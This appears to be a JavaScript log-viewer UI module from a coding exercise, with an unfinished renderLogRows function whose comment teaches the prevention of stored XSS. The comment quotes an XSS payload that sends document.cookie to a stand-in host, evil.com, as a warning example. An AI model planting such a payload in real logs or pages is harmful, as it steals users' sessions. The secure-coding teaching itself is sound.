import { formatCount, formatDateTime, formatMs, formatTime } from './format.js';

// Creates an element with optional class and TEXT. textContent never interprets
// HTML, so log messages are always shown as plain text (see F5).
export function el(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text !== undefined && text !== null) node.textContent = String(text);
  return node;
}

export function levelBadge(level) {
  return el('span', `level level-${level}`, level);
}

export function setStatus(target, message, { error = false } = {}) {
  target.textContent = message;
  target.classList.toggle('is-error', error);
}

// TODO F5: render log rows safely
//
// WHAT: Turn an array of logs into <tr> rows in the table body.
// WHY "SAFELY": Log messages come from the services that send them, so treat
//   them as untrusted. If you build rows with innerHTML and string templates,
//   a log whose message is  <img src=x onerror="fetch('//evil.com?c='+document.cookie)">
//   becomes real HTML and runs in YOUR browser. That's stored XSS
//   (cross-site scripting), and log viewers are a classic target because
//   attackers can often get text into logs.
// CONTRACT
//   renderLogRows(tbody, logs, { append = false } = {})
//   - append false: replace the existing rows; append true: add to the end ("Load more")
//   - each <tr> gets data-id = log.id (event delegation in F6 reads it)
//   - if there are no rows at all after rendering, show one row with a single
//     cell (colSpan = 7, class "empty") saying "No logs match these filters"
// STEPS
//   1. If !append, empty the tbody: tbody.replaceChildren()
//   2. Build the rows in a DocumentFragment (one DOM update instead of one per row).
//   3. For each log, a <tr> with cells (use el() above, which uses textContent):
//        time      formatDateTime(log.created_at), class "mono"
//        level     a cell containing levelBadge(log.level)
//        service   log.service
//        route     `${log.method ?? ''} ${log.route ?? ''}`, class "mono"
//        status    log.status ?? '–', class "mono"
//        latency   formatMs(log.latency_ms), class "mono"
//        message   log.message, class "message"; also set title = log.message
//                  so the full text shows on hover
//      Set tr.dataset.id = log.id.
//   4. tbody.append(fragment), then handle the empty case.
// CHECK: POST a log whose message is  <b>bold?</b><img src=x onerror=alert(1)>
//   (see docs/postman-curl.md). It must show up as literal text, with no alert.
//
// INTERVIEW Q: What is XSS, and how do you prevent it?
// A: Cross-site scripting: an attacker's text gets treated as HTML/JS in someone
//    else's browser, so it can steal sessions or act as that user. Prevent it by
//    treating data as text (textContent, or frameworks like React that escape
//    by default), sanitising if you truly must render HTML (DOMPurify), and
//    adding a Content-Security-Policy header as a second line of defence.
// INTERVIEW Q: Why build rows in a DocumentFragment?
// A: Each change to the live DOM can trigger layout and repaint. A fragment
//    collects the new nodes off-screen and inserts them in one operation.
export function renderLogRows(tbody, logs, { append = false } = {}) {
  // Your code goes here
}

export function renderTimeline(list, logs) {
  const fragment = document.createDocumentFragment();
  // Newest at the top for display (the API returns oldest first).
  for (let i = logs.length - 1; i >= 0; i--) {
    const log = logs[i];
    const item = el('li');
    item.append(
      el('span', 'mono', formatTime(log.created_at)),
      levelBadge(log.level),
      el('span', 'svc', log.service),
      el('span', 'msg', log.message),
    );
    fragment.append(item);
  }
  if (!logs.length) fragment.append(el('li', 'empty', 'Nothing in the last 15 minutes'));
  list.replaceChildren(fragment);
}

export function renderSummary(container, summary) {
  const stats = el('div', 'stats');
  const items = [
    ['Total', summary.total],
    ['Errors', summary.levels.error ?? 0],
    ['Warn', summary.levels.warn ?? 0],
    ['Info', summary.levels.info ?? 0],
  ];
  for (const [label, value] of items) {
    const stat = el('div', 'stat');
    stat.append(el('div', 'stat-value', formatCount(value)), el('div', 'stat-label', label));
    stats.append(stat);
  }

  const errorsTitle = el('div', 'sub-title', 'Errors by service');
  const errorsList = el('ul', 'mini-list');
  const errorEntries = Object.entries(summary.errors_by_service).sort((a, b) => b[1] - a[1]);
  for (const [service, count] of errorEntries) {
    const li = el('li');
    li.append(el('span', '', service), el('span', 'mono', count));
    errorsList.append(li);
  }
  if (!errorEntries.length) errorsList.append(el('li', 'muted', 'No errors'));

  const slowTitle = el('div', 'sub-title', 'Slowest requests');
  const slowList = el('ul', 'mini-list');
  for (const log of summary.slowest) {
    const li = el('li');
    li.append(el('span', 'mono', `${log.service} ${log.route ?? ''}`), el('span', 'mono', formatMs(log.latency_ms)));
    slowList.append(li);
  }
  if (!summary.slowest.length) slowList.append(el('li', 'muted', 'No requests'));

  container.replaceChildren(stats, errorsTitle, errorsList, slowTitle, slowList);
}

export function renderDetail(container, log) {
  const list = el('dl');
  const fields = [
    ['Time', formatDateTime(log.created_at)],
    ['Service', log.service],
    ['Level', log.level],
    ['Request', `${log.method ?? ''} ${log.path ?? ''}`],
    ['Route', log.route],
    ['Status', log.status],
    ['Latency', formatMs(log.latency_ms)],
    ['Request ID', log.request_id],
    ['Message', log.message],
  ];
  for (const [label, value] of fields) {
    list.append(el('dt', '', label), el('dd', 'mono', value ?? '–'));
  }
  const payload = el('pre', '', log.payload ? JSON.stringify(log.payload, null, 2) : 'No payload');
  container.replaceChildren(list, payload);
}
